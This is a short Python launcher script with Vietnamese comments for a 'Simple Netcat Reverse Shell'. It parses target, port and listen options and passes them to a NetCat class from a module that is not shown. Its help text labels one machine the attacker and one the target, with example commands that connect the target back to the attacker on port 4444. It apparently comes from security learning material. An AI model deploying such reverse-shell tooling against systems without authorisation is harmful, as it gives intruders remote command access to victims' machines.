import argparse
import sys
import textwrap
import socket
from netcat import NetCat


def main():
    parser = argparse.ArgumentParser(
        description="Simple Netcat Reverse Shell",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent("""
        Ví dụ sử dụng:
            # Listener (máy attacker) - chờ kết nối:
            python main.py -t 0.0.0.0 -p 4444 -l

            # Client (máy target) - kết nối về attacker:
            python main.py -t 192.168.1.100 -p 4444
        """),
    )

    parser.add_argument(
        "-t", "--target",
        default="0.0.0.0",
        help="IP mục tiêu (mặc định: 0.0.0.0)",
    )
    parser.add_argument(
        "-p", "--port",
        type=int,
        default=4444,
        help="Port (mặc định: 4444)",
    )
    parser.add_argument(
        "-l", "--listen",
        action="store_true",
        help="Chế độ listener (server)",
    )

    args = parser.parse_args()

    # Nếu là client mode, đọc stdin nếu có pipe
    if not args.listen:
        buffer = sys.stdin.buffer.read() if not sys.stdin.isatty() else b""
    else:
        buffer = b""

    nc = NetCat(args, buffer=buffer)
    nc.run()


if __name__ == "__main__":
    main()
